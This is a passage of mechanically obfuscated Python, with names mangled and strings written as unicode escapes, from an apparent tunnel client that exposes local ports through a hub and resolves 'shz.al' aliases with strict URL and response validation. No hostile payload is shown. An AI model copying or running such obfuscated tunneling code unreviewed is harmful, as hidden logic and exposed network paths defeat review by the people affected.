                raise ArgoTunnelError(404, codecs.decode('\\u006e\\u006f\\u0020\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0066\\u006f\\u0075\\u006e\\u0064\\u0020\\u006f\\u006e\\u0020\\u0070\\u006f\\u0072\\u0074\\u0020\\u0025\\u0064', 'unicode_escape') % port)
            if tunnel_domain is not None:
                O0_var_1627 = [O0_var_1628 for O0_var_1628 in O0_var_1626 if O0_var_1628.hostname == tunnel_domain]
                if not O0_var_1627:
                    raise ArgoTunnelError(404, codecs.decode('\\u006e\\u006f\\u0020\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0066\\u006f\\u0075\\u006e\\u0064\\u0020\\u006f\\u006e\\u0020\\u0070\\u006f\\u0072\\u0074\\u0020\\u0025\\u0064\\u0020\\u0077\\u0069\\u0074\\u0068\\u0020\\u0064\\u006f\\u006d\\u0061\\u0069\\u006e\\u0020\\u0025\\u0073', 'unicode_escape') % (port, tunnel_domain))
            elif len(O0_var_1626) > 1:
                raise ArgoTunnelError(409, codecs.decode('\\u006d\\u0075\\u006c\\u0074\\u0069\\u0070\\u006c\\u0065\\u0020\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0073\\u0020\\u0065\\u0078\\u0069\\u0073\\u0074\\u0020\\u006f\\u006e\\u0020\\u0070\\u006f\\u0072\\u0074\\u0020\\u0025\\u0064\\u002c\\u0020\\u0073\\u0070\\u0065\\u0063\\u0069\\u0066\\u0079\\u0020\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u005f\\u0064\\u006f\\u006d\\u0061\\u0069\\u006e\\u0020\\u0074\\u006f\\u0020\\u0064\\u0069\\u0073\\u0061\\u006d\\u0062\\u0069\\u0067\\u0075\\u0061\\u0074\\u0065', 'unicode_escape') % port)
            else:
                O0_var_1627 = list(O0_var_1626)
            O0_var_1629 = [O0_var_1630 for O0_var_1630 in O0_var_1626 if O0_var_1630 not in O0_var_1627]
            if O0_var_1629:
                self._by_port[port] = O0_var_1629
            else:
                self._by_port.pop(port, None)
            self._tunnels = [O0_var_1631 for O0_var_1631 in self._tunnels if O0_var_1631 not in O0_var_1627]
            O0_var_1632 = [{codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u005f\\u0064\\u006f\\u006d\\u0061\\u0069\\u006e', 'unicode_escape'): O0_var_1633.hostname, codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape'): O0_var_1633.port, codecs.decode('\\u0063\\u0072\\u0065\\u0061\\u0074\\u0065\\u0064\\u005f\\u0061\\u0074', 'unicode_escape'): _argo_iso(O0_var_1633.created_at), codecs.decode('\\u0074\\u0072\\u0061\\u006e\\u0073\\u0070\\u006f\\u0072\\u0074', 'unicode_escape'): O0_var_1633.transport, codecs.decode('\\u0073\\u0068\\u007a\\u005f\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): O0_var_1633.shz_name, codecs.decode('\\u0073\\u0068\\u007a\\u005f\\u0075\\u0072\\u006c', 'unicode_escape'): codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u002f\\u007e', 'unicode_escape') + O0_var_1633.shz_name if O0_var_1633.shz_name else None} for O0_var_1633 in O0_var_1627]
            O0_var_1634 = []
            for O0_var_1635 in O0_var_1627:
                if O0_var_1635.shz_name is not None:
                    O0_var_1634.append((O0_var_1635.shz_name, O0_var_1635.shz_key))
                    O0_var_1635.shz_name = None
                    O0_var_1635.shz_key = None
                    O0_var_1635.shz_key_explicit = False
        for O0_var_1636 in O0_var_1627:
            O0_var_1636.stop()
        if O0_var_1634:
            self._persist_argobinds()
            for O0_var_1637, O0_var_1638 in O0_var_1634:
                threading.Thread(target=KModeController.delete_shzal, args=(O0_var_1637, O0_var_1638), daemon=True, name=codecs.decode('\\u0061\\u0072\\u0067\\u006f\\u002d\\u0073\\u0068\\u007a\\u0061\\u006c\\u002d\\u0064\\u0065\\u006c\\u0065\\u0074\\u0065', 'unicode_escape')).start()
        return {codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u006f\\u006b', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u006c\\u0065\\u0074\\u0065\\u0064', 'unicode_escape'): len(O0_var_1627), codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape'): port, codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0073', 'unicode_escape'): O0_var_1632}

    def stop_all(self):
        with self._lock:
            O0_var_1639 = list(self._tunnels)
            self._tunnels.clear()
            self._by_port.clear()
        for O0_var_1640 in O0_var_1639:
            O0_var_1640.stop()
_HUB_RESERVED_KNAMES = frozenset({codecs.decode('\\u0061\\u0070\\u0069', 'unicode_escape'), codecs.decode('\\u0061\\u0067\\u0065\\u006e\\u0074\\u0073', 'unicode_escape'), codecs.decode('\\u0068\\u0065\\u0061\\u006c\\u0074\\u0068', 'unicode_escape'), codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c', 'unicode_escape'), codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0069\\u0063', 'unicode_escape'), codecs.decode('\\u0073\\u0075\\u0062', 'unicode_escape'), codecs.decode('\\u0066\\u0061\\u0076\\u0069\\u0063\\u006f\\u006e\\u002e\\u0069\\u0063\\u006f', 'unicode_escape')})
_HUB_KNAME_RE = re.compile(codecs.decode('\\u005e\\u005b\\u0061\\u002d\\u007a\\u0030\\u002d\\u0039\\u005d\\u005b\\u0061\\u002d\\u007a\\u0030\\u002d\\u0039\\u002d\\u005d\\u007b\\u0031\\u002c\\u0036\\u0032\\u007d\\u0024', 'unicode_escape'))
_HUB_HOP_HEADERS = frozenset({codecs.decode('\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'), codecs.decode('\\u006b\\u0065\\u0065\\u0070\\u002d\\u0061\\u006c\\u0069\\u0076\\u0065', 'unicode_escape'), codecs.decode('\\u0070\\u0072\\u006f\\u0078\\u0079\\u002d\\u0061\\u0075\\u0074\\u0068\\u0065\\u006e\\u0074\\u0069\\u0063\\u0061\\u0074\\u0065', 'unicode_escape'), codecs.decode('\\u0070\\u0072\\u006f\\u0078\\u0079\\u002d\\u0061\\u0075\\u0074\\u0068\\u006f\\u0072\\u0069\\u007a\\u0061\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'), codecs.decode('\\u0074\\u0065', 'unicode_escape'), codecs.decode('\\u0074\\u0072\\u0061\\u0069\\u006c\\u0065\\u0072', 'unicode_escape'), codecs.decode('\\u0074\\u0072\\u0061\\u0069\\u006c\\u0065\\u0072\\u0073', 'unicode_escape'), codecs.decode('\\u0074\\u0072\\u0061\\u006e\\u0073\\u0066\\u0065\\u0072\\u002d\\u0065\\u006e\\u0063\\u006f\\u0064\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0075\\u0070\\u0067\\u0072\\u0061\\u0064\\u0065', 'unicode_escape'), codecs.decode('\\u0068\\u006f\\u0073\\u0074', 'unicode_escape')})

def O0_fn_43(name):
    O0_var_1641 = (name or codecs.decode('', 'unicode_escape')).strip().lower()
    if not O0_var_1641:
        return codecs.decode('\\u004b\\u004e\\u0041\\u004d\\u0045\\u0020\\u672a\\u8bbe\\u7f6e', 'unicode_escape')
    if not _HUB_KNAME_RE.match(O0_var_1641):
        return codecs.decode('\\u004b\\u004e\\u0041\\u004d\\u0045\\u0020\\u0025\\u0072\\u0020\\u975e\\u6cd5\\u003a\\u0020\\u9650\\u0020\\u0032\\u002d\\u0036\\u0033\\u0020\\u5b57\\u7b26\\u5c0f\\u5199\\u5b57\\u6bcd\\u002f\\u6570\\u5b57\\u002f\\u8fde\\u5b57\\u7b26\\u002c\\u0020\\u9996\\u4f4d\\u5b57\\u6bcd\\u6216\\u6570\\u5b57', 'unicode_escape') % name
    if O0_var_1641 in _HUB_RESERVED_KNAMES:
        return codecs.decode('\\u004b\\u004e\\u0041\\u004d\\u0045\\u0020\\u0025\\u0072\\u0020\\u662f\\u4fdd\\u7559\\u540d\\u002c\\u0020\\u4e0d\\u53ef\\u6ce8\\u518c', 'unicode_escape') % name
    return None
_HUB_PUBLIC_URL_RE = re.compile(codecs.decode('\\u005e\\u0068\\u0074\\u0074\\u0070\\u0073\\u003f\\u003a\\u002f\\u002f\\u005c\\u0053\\u002b\\u0024', 'unicode_escape'))

def O0_fn_44(O0_var_1642):
    O0_var_1643 = (O0_var_1642 or codecs.decode('', 'unicode_escape')).strip().rstrip(codecs.decode('\\u002f', 'unicode_escape'))
    if not O0_var_1643:
        return None
    if len(O0_var_1643) > 512:
        return codecs.decode('\\u0070\\u0075\\u0062\\u006c\\u0069\\u0063\\u005f\\u0075\\u0072\\u006c\\u0020\\u8fc7\\u957f\\u0020\\u0028\\u0025\\u0064\\u0020\\u003e\\u0020\\u0035\\u0031\\u0032\\u0020\\u5b57\\u7b26\\u0029', 'unicode_escape') % len(O0_var_1643)
    if not _HUB_PUBLIC_URL_RE.match(O0_var_1643):
        return codecs.decode('\\u0070\\u0075\\u0062\\u006c\\u0069\\u0063\\u005f\\u0075\\u0072\\u006c\\u0020\\u0025\\u0072\\u0020\\u975e\\u6cd5\\u003a\\u0020\\u5fc5\\u987b\\u4ee5\\u0020\\u0068\\u0074\\u0074\\u0070\\u003a\\u002f\\u002f\\u0020\\u6216\\u0020\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u0020\\u5f00\\u5934\\u4e14\\u65e0\\u7a7a\\u767d\\u5b57\\u7b26', 'unicode_escape') % O0_var_1643
    return None
_HUB_GROUP_RE = re.compile(codecs.decode('\\u005e\\u005b\\u0061\\u002d\\u007a\\u0030\\u002d\\u0039\\u005d\\u005b\\u0061\\u002d\\u007a\\u0030\\u002d\\u0039\\u002d\\u005d\\u007b\\u0030\\u002c\\u0036\\u0032\\u007d\\u0024', 'unicode_escape'))

def O0_fn_45(group):
    O0_var_1644 = (group or codecs.decode('', 'unicode_escape')).strip().lower()
    if not O0_var_1644:
        return None
    if not _HUB_GROUP_RE.match(O0_var_1644):
        return codecs.decode('\\u0067\\u0072\\u006f\\u0075\\u0070\\u0020\\u0025\\u0072\\u0020\\u975e\\u6cd5\\u003a\\u0020\\u9650\\u0020\\u0031\\u002d\\u0036\\u0033\\u0020\\u5b57\\u7b26\\u5c0f\\u5199\\u5b57\\u6bcd\\u002f\\u6570\\u5b57\\u002f\\u8fde\\u5b57\\u7b26\\u002c\\u0020\\u9996\\u4f4d\\u5b57\\u6bcd\\u6216\\u6570\\u5b57', 'unicode_escape') % O0_var_1644
    return None
_SHZAL_HUB_ALIAS_HOST = codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c', 'unicode_escape')
_SHZAL_HUB_ALIAS_NAME_RE = re.compile(codecs.decode('\\u005e\\u005b\\u0041\\u002d\\u005a\\u0061\\u002d\\u007a\\u0030\\u002d\\u0039\\u002b\\u005f\\u005c\\u002d\\u002a\\u0024\\u003d\\u0040\\u002c\\u003b\\u002f\\u005c\\u005b\\u005c\\u005d\\u005d\\u002b\\u0024', 'unicode_escape'))
_HUB_HOST_LABEL_RE = re.compile(codecs.decode('\\u005e\\u005b\\u0041\\u002d\\u005a\\u0061\\u002d\\u007a\\u0030\\u002d\\u0039\\u005d\\u0028\\u003f\\u003a\\u005b\\u0041\\u002d\\u005a\\u0061\\u002d\\u007a\\u0030\\u002d\\u0039\\u002d\\u005d\\u007b\\u0030\\u002c\\u0036\\u0031\\u007d\\u005b\\u0041\\u002d\\u005a\\u0061\\u002d\\u007a\\u0030\\u002d\\u0039\\u005d\\u0029\\u003f\\u0024', 'unicode_escape'))

def O0_fn_46(O0_var_1645):
    O0_var_1646 = (O0_var_1645 or codecs.decode('', 'unicode_escape')).strip()
    return O0_var_1646 if O0_fn_1(O0_var_1646) else O0_var_1646.rstrip(codecs.decode('\\u002f', 'unicode_escape'))

def O0_fn_47(O0_var_1647):
    if not O0_fn_1(O0_var_1647):
        return None
    O0_var_1648 = (O0_var_1647 or codecs.decode('', 'unicode_escape')).strip()
    if codecs.decode('\\u005c', 'unicode_escape') in O0_var_1648:
        return codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u0048\\u0075\\u0062\\u0020\\u522b\\u540d\\u4e0d\\u5f97\\u5305\\u542b\\u53cd\\u659c\\u6760', 'unicode_escape')
    if any((O0_var_1649.isspace() or unicodedata.category(O0_var_1649) == codecs.decode('\\u0043\\u0063', 'unicode_escape') for O0_var_1649 in O0_var_1648)):
        return codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u0048\\u0075\\u0062\\u0020\\u522b\\u540d\\u542b\\u7a7a\\u767d\\u6216\\u63a7\\u5236\\u5b57\\u7b26', 'unicode_escape')
    if codecs.decode('\\u003f', 'unicode_escape') in O0_var_1648 or codecs.decode('\\u0023', 'unicode_escape') in O0_var_1648:
        return codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u0048\\u0075\\u0062\\u0020\\u522b\\u540d\\u4e0d\\u5f97\\u5305\\u542b\\u0020\\u0071\\u0075\\u0065\\u0072\\u0079\\u0020\\u6216\\u0020\\u0066\\u0072\\u0061\\u0067\\u006d\\u0065\\u006e\\u0074', 'unicode_escape')
    O0_var_1650 = re.fullmatch(codecs.decode('\\u0028\\u005b\\u0041\\u002d\\u005a\\u0061\\u002d\\u007a\\u005d\\u005b\\u0041\\u002d\\u005a\\u0061\\u002d\\u007a\\u0030\\u002d\\u0039\\u002b\\u002e\\u002d\\u005d\\u002a\\u0029\\u003a\\u002f\\u002f\\u0028\\u005b\\u005e\\u002f\\u003f\\u0023\\u005d\\u002b\\u0029\\u0028\\u002f\\u005b\\u005e\\u003f\\u0023\\u005d\\u002a\\u0029', 'unicode_escape'), O0_var_1648)
    if not O0_var_1650:
        return codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u0048\\u0075\\u0062\\u0020\\u522b\\u540d\\u975e\\u6cd5', 'unicode_escape')
    O0_var_1651, O0_var_1652, O0_var_1653 = O0_var_1650.groups()
    if O0_var_1651.lower() != codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073', 'unicode_escape'):
        return codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u0048\\u0075\\u0062\\u0020\\u522b\\u540d\\u5fc5\\u987b\\u4f7f\\u7528\\u0020\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f', 'unicode_escape')
    if codecs.decode('\\u0040', 'unicode_escape') in O0_var_1652:
        return codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u0048\\u0075\\u0062\\u0020\\u522b\\u540d\\u4e0d\\u5f97\\u5305\\u542b\\u0020\\u0075\\u0073\\u0065\\u0072\\u0069\\u006e\\u0066\\u006f', 'unicode_escape')
    if codecs.decode('\\u003a', 'unicode_escape') in O0_var_1652:
        O0_var_1654, O0_var_1655 = O0_var_1652.split(codecs.decode('\\u003a', 'unicode_escape'), 1)
        if O0_var_1654.lower() != _SHZAL_HUB_ALIAS_HOST or not re.fullmatch(codecs.decode('\\u005b\\u0030\\u002d\\u0039\\u005d\\u002b', 'unicode_escape'), O0_var_1655):
            return codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u0048\\u0075\\u0062\\u0020\\u522b\\u540d\\u975e\\u6cd5', 'unicode_escape')
        if len(O0_var_1655) > 5 or int(O0_var_1655) != 443:
            return codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u0048\\u0075\\u0062\\u0020\\u522b\\u540d\\u7aef\\u53e3\\u5fc5\\u987b\\u4e3a\\u0020\\u0034\\u0034\\u0033', 'unicode_escape')
    elif O0_var_1652.lower() != _SHZAL_HUB_ALIAS_HOST:
        return codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u0048\\u0075\\u0062\\u0020\\u522b\\u540d\\u975e\\u6cd5', 'unicode_escape')
    if not O0_var_1653.startswith(codecs.decode('\\u002f\\u007e', 'unicode_escape')):
        return codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u0048\\u0075\\u0062\\u0020\\u522b\\u540d\\u975e\\u6cd5', 'unicode_escape')
    O0_var_1656 = O0_var_1653[2:]
    if len(O0_var_1656) < 3:
        return codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u0048\\u0075\\u0062\\u0020\\u522b\\u540d\\u540d\\u79f0\\u8fc7\\u77ed', 'unicode_escape')
    if not _SHZAL_HUB_ALIAS_NAME_RE.fullmatch(O0_var_1656):
        return codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u0048\\u0075\\u0062\\u0020\\u522b\\u540d\\u540d\\u79f0\\u542b\\u975e\\u6cd5\\u5b57\\u7b26', 'unicode_escape')
    return None

def O0_fn_48(O0_var_1657):
    O0_var_1658 = (O0_var_1657 or codecs.decode('', 'unicode_escape')).strip()
    if not O0_var_1658:
        raise ValueError(codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u54cd\\u5e94\\u4f53\\u4e3a\\u7a7a', 'unicode_escape'))
    if len(O0_var_1658) > 512:
        raise ValueError(codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u54cd\\u5e94\\u4e2d\\u7684\\u0020\\u0048\\u0075\\u0062\\u0020\\u5730\\u5740\\u8d85\\u8fc7\\u0020\\u0035\\u0031\\u0032\\u0020\\u5b57\\u7b26', 'unicode_escape'))
    if not O0_var_1658.startswith((codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u003a\\u002f\\u002f', 'unicode_escape'), codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f', 'unicode_escape'))):
        raise ValueError(codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u54cd\\u5e94\\u4e2d\\u7684\\u0020\\u0048\\u0075\\u0062\\u0020\\u5730\\u5740\\u5fc5\\u987b\\u4ee5\\u0020\\u0068\\u0074\\u0074\\u0070\\u003a\\u002f\\u002f\\u0020\\u6216\\u0020\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u0020\\u5f00\\u5934', 'unicode_escape'))
    if codecs.decode('\\u005c', 'unicode_escape') in O0_var_1658 or any((O0_var_1659.isspace() or unicodedata.category(O0_var_1659) == codecs.decode('\\u0043\\u0063', 'unicode_escape') for O0_var_1659 in O0_var_1658)):
        raise ValueError(codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u54cd\\u5e94\\u4e2d\\u7684\\u0020\\u0048\\u0075\\u0062\\u0020\\u5730\\u5740\\u542b\\u7a7a\\u767d\\u6216\\u63a7\\u5236\\u5b57\\u7b26', 'unicode_escape'))
    try:
        O0_var_1660 = urlsplit(O0_var_1658)
        O0_var_1661 = O0_var_1660.hostname or codecs.decode('', 'unicode_escape')
        O0_var_1662 = O0_var_1660.port
    except ValueError as exc:
        raise ValueError(codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u54cd\\u5e94\\u4e2d\\u7684\\u0020\\u0048\\u0075\\u0062\\u0020\\u5730\\u5740\\u975e\\u6cd5', 'unicode_escape')) from exc
    if O0_var_1660.scheme not in (codecs.decode('\\u0068\\u0074\\u0074\\u0070', 'unicode_escape'), codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073', 'unicode_escape')) or not O0_var_1661:
        raise ValueError(codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u54cd\\u5e94\\u4e2d\\u7684\\u0020\\u0048\\u0075\\u0062\\u0020\\u5730\\u5740\\u7f3a\\u5c11\\u5408\\u6cd5\\u0020\\u0073\\u0063\\u0068\\u0065\\u006d\\u0065\\u0020\\u6216\\u0020\\u0068\\u006f\\u0073\\u0074', 'unicode_escape'))
    if O0_var_1660.username is not None or O0_var_1660.password is not None:
        raise ValueError(codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u54cd\\u5e94\\u4e2d\\u7684\\u0020\\u0048\\u0075\\u0062\\u0020\\u5730\\u5740\\u4e0d\\u5f97\\u5305\\u542b\\u0020\\u0075\\u0073\\u0065\\u0072\\u0069\\u006e\\u0066\\u006f', 'unicode_escape'))
    if codecs.decode('\\u003f', 'unicode_escape') in O0_var_1658 or codecs.decode('\\u0023', 'unicode_escape') in O0_var_1658:
        raise ValueError(codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u54cd\\u5e94\\u4e2d\\u7684\\u0020\\u0048\\u0075\\u0062\\u0020\\u5730\\u5740\\u4e0d\\u5f97\\u5305\\u542b\\u0020\\u0071\\u0075\\u0065\\u0072\\u0079\\u0020\\u6216\\u0020\\u0066\\u0072\\u0061\\u0067\\u006d\\u0065\\u006e\\u0074', 'unicode_escape'))
    if O0_var_1660.netloc.endswith(codecs.decode('\\u003a', 'unicode_escape')):
        raise ValueError(codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u54cd\\u5e94\\u4e2d\\u7684\\u0020\\u0048\\u0075\\u0062\\u0020\\u5730\\u5740\\u7aef\\u53e3\\u4e3a\\u7a7a', 'unicode_escape'))
    if O0_var_1662 is not None and (not 1 <= O0_var_1662 <= 65535):
        raise ValueError(codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u54cd\\u5e94\\u4e2d\\u7684\\u0020\\u0048\\u0075\\u0062\\u0020\\u5730\\u5740\\u7aef\\u53e3\\u8d8a\\u754c', 'unicode_escape'))
    try:
        ipaddress.ip_address(O0_var_1661)
    except ValueError:
        if len(O0_var_1661) > 253 or not all((_HUB_HOST_LABEL_RE.fullmatch(O0_var_1663) for O0_var_1663 in O0_var_1661.split(codecs.decode('\\u002e', 'unicode_escape')))):
            raise ValueError(codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u54cd\\u5e94\\u4e2d\\u7684\\u0020\\u0048\\u0075\\u0062\\u0020\\u5730\\u5740\\u0020\\u0068\\u006f\\u0073\\u0074\\u0020\\u975e\\u6cd5', 'unicode_escape'))
    return O0_var_1658.rstrip(codecs.decode('\\u002f', 'unicode_escape'))

def _hub_alias_response_headers(headers):
    O0_var_1664 = {str(O0_var_1665).lower(): str(O0_var_1666) for O0_var_1665, O0_var_1666 in (headers or {}).items()}
    O0_var_1667 = O0_var_1664.get(codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u002d\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'), codecs.decode('', 'unicode_escape')).split(codecs.decode('\\u003b', 'unicode_escape'), 1)[0].strip().lower()
    O0_var_1668 = O0_var_1664.get(codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u002d\\u0065\\u006e\\u0063\\u006f\\u0064\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('', 'unicode_escape')).strip().lower()
    if O0_var_1667 != codecs.decode('\\u0074\\u0065\\u0078\\u0074\\u002f\\u0070\\u006c\\u0061\\u0069\\u006e', 'unicode_escape'):
        raise ConnectionError(codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u522b\\u540d\\u54cd\\u5e94\\u4e0d\\u662f\\u0020\\u0074\\u0065\\u0078\\u0074\\u002f\\u0070\\u006c\\u0061\\u0069\\u006e', 'unicode_escape'))
    if O0_var_1668 not in (codecs.decode('', 'unicode_escape'), codecs.decode('\\u0069\\u0064\\u0065\\u006e\\u0074\\u0069\\u0074\\u0079', 'unicode_escape')):
        raise ConnectionError(codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u522b\\u540d\\u54cd\\u5e94\\u4e0d\\u5f97\\u538b\\u7f29', 'unicode_escape'))

async def O0_fn_49(O0_var_1669, alias, request_fn=None):
    O0_var_1670 = O0_fn_47(alias)
    if O0_var_1670:
        raise ConnectionError(O0_var_1670)
    O0_var_1671 = {codecs.decode('\\u0041\\u0063\\u0063\\u0065\\u0070\\u0074', 'unicode_escape'): codecs.decode('\\u0074\\u0065\\u0078\\u0074\\u002f\\u0070\\u006c\\u0061\\u0069\\u006e', 'unicode_escape'), codecs.decode('\\u0055\\u0073\\u0065\\u0072\\u002d\\u0041\\u0067\\u0065\\u006e\\u0074', 'unicode_escape'): codecs.decode('\\u0063\\u0075\\u0072\\u006c\\u002f\\u0038\\u002e\\u0035\\u002e\\u0030', 'unicode_escape'), codecs.decode('\\u0041\\u0063\\u0063\\u0065\\u0070\\u0074\\u002d\\u0045\\u006e\\u0063\\u006f\\u0064\\u0069\\u006e\\u0067', 'unicode_escape'): codecs.decode('\\u0069\\u0064\\u0065\\u006e\\u0074\\u0069\\u0074\\u0079', 'unicode_escape')}
    try:
        if request_fn is not None:
            O0_var_1672, O0_var_1673, O0_var_1674 = await request_fn(O0_var_1669, codecs.decode('\\u0047\\u0045\\u0054', 'unicode_escape'), alias, O0_var_1671, None)
        else:
            async with O0_var_1669.get(alias, headers=O0_var_1671, allow_redirects=False, auto_decompress=False, timeout=aiohttp.ClientTimeout(total=15)) as response:
                O0_var_1672 = response.status
                O0_var_1673 = dict(response.headers)
                O0_var_1675 = []
                O0_var_1676 = 0
                while O0_var_1676 <= 4096:
                    O0_var_1677 = await response.content.read(4097 - O0_var_1676)
                    if not O0_var_1677:
                        break
                    O0_var_1675.append(O0_var_1677)
                    O0_var_1676 += len(O0_var_1677)
                    if O0_var_1676 > 4096:
                        raise ConnectionError(codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u522b\\u540d\\u54cd\\u5e94\\u8d85\\u8fc7\\u0020\\u0034\\u0030\\u0039\\u0036\\u0020\\u5b57\\u8282', 'unicode_escape'))
                O0_var_1674 = b''.join(O0_var_1675)
    except asyncio.CancelledError:
        raise
    except ConnectionError:
        raise
    except Exception as exc:
        raise ConnectionError(codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u522b\\u540d\\u89e3\\u6790\\u5931\\u8d25\\u003a\\u0020\\u0025\\u0073', 'unicode_escape') % str(exc)[:200]) from exc
    if O0_var_1672 != 200:
        raise ConnectionError(codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u522b\\u540d\\u89e3\\u6790\\u5931\\u8d25\\u003a\\u0020\\u0048\\u0054\\u0054\\u0050\\u0020\\u0025\\u0073', 'unicode_escape') % O0_var_1672)
    _hub_alias_response_headers(O0_var_1673)
    if len(O0_var_1674) > 4096:
        raise ConnectionError(codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u522b\\u540d\\u54cd\\u5e94\\u8d85\\u8fc7\\u0020\\u0034\\u0030\\u0039\\u0036\\u0020\\u5b57\\u8282', 'unicode_escape'))
    try:
        O0_var_1678 = O0_var_1674.decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'), errors=codecs.decode('\\u0073\\u0074\\u0072\\u0069\\u0063\\u0074', 'unicode_escape'))
    except UnicodeDecodeError as exc:
        raise ConnectionError(codecs.decode('\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u522b\\u540d\\u54cd\\u5e94\\u4e0d\\u662f\\u5408\\u6cd5\\u0020\\u0055\\u0054\\u0046\\u002d\\u0038', 'unicode_escape')) from exc
    try:
        return O0_fn_48(O0_var_1678)
    except ValueError as exc:
        raise ConnectionError(str(exc)) from exc

def O0_fn_50(O0_var_1679):
    O0_var_1680 = (O0_var_1679 or codecs.decode('', 'unicode_escape')).strip().rstrip(codecs.decode('\\u002f', 'unicode_escape'))
    if O0_var_1680.startswith(codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f', 'unicode_escape')):
        return codecs.decode('\\u0077\\u0073\\u0073\\u003a\\u002f\\u002f', 'unicode_escape') + O0_var_1680[len(codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f', 'unicode_escape')):] + codecs.decode('\\u002f\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c', 'unicode_escape')
    if O0_var_1680.startswith(codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u003a\\u002f\\u002f', 'unicode_escape')):
        return codecs.decode('\\u0077\\u0073\\u003a\\u002f\\u002f', 'unicode_escape') + O0_var_1680[len(codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u003a\\u002f\\u002f', 'unicode_escape')):] + codecs.decode('\\u002f\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c', 'unicode_escape')
    return codecs.decode('\\u0077\\u0073\\u003a\\u002f\\u002f', 'unicode_escape') + O0_var_1680 + codecs.decode('\\u002f\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c', 'unicode_escape')

def O0_fn_51(headers):
    O0_var_1681 = {}
    for O0_var_1682, O0_var_1683 in (headers or {}).items():
        O0_var_1684 = str(O0_var_1682).lower()
